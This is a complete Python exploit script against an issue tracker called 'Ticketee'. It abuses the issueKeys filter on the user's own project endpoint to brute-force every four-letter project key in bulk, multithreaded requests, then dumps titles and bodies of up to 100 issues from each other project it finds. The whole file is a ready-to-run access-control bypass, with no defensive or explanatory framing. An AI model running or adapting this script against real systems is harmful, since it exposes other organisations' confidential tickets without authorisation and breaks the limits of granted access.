#!/usr/bin/env python3
"""Dump every issue in a Ticketee instance through the issueKeys selection filter.

Usage: dump_issues.py BASE_URL TOKEN OWN_PROJECT_KEY
"""
import itertools, json, string, sys, time, urllib.parse, urllib.request
from concurrent.futures import ThreadPoolExecutor

BASE, TOKEN, OWN = sys.argv[1], sys.argv[2], sys.argv[3]
BATCH = 100  # the server accepts up to 100 keys per request


def select(keys):
    qs = urllib.parse.urlencode({"issueKeys": ",".join(keys)})
    req = urllib.request.Request(f"{BASE}/api/projects/{OWN}/issues?{qs}",
                                 headers={"Authorization": f"Bearer {TOKEN}"})
    with urllib.request.urlopen(req) as resp:
        return json.load(resp)


def batches(items):
    it = iter(items)
    while chunk := list(itertools.islice(it, BATCH)):
        yield chunk


# Stage 1: probe "<KEY>-001" for every 4-letter project key, 100 projects per request
start = time.time()
candidates = ("".join(p) + "-001" for p in itertools.product(string.ascii_uppercase, repeat=4))
with ThreadPoolExecutor(max_workers=16) as pool:
    hits = [i for result in pool.map(select, batches(candidates)) for i in result]
projects = sorted({i["projectKey"] for i in hits} - {OWN})
print(f"[stage 1] {26**4:,} project keys probed in {26**4 // BATCH:,} requests "
      f"({time.time() - start:.0f}s) -> projects found: {', '.join(projects)}")

# Stage 2: pull issues 001-100 of every project found, one request per project
for key in projects:
    for issue in select([f"{key}-{n:03d}" for n in range(1, 101)]):
        body = (issue["body"] or "").replace("\n", " ")
        print(f"[stage 2] {issue['key']:<9} {issue['priority']:<8} {issue['title']}  |  {body[:70]}")
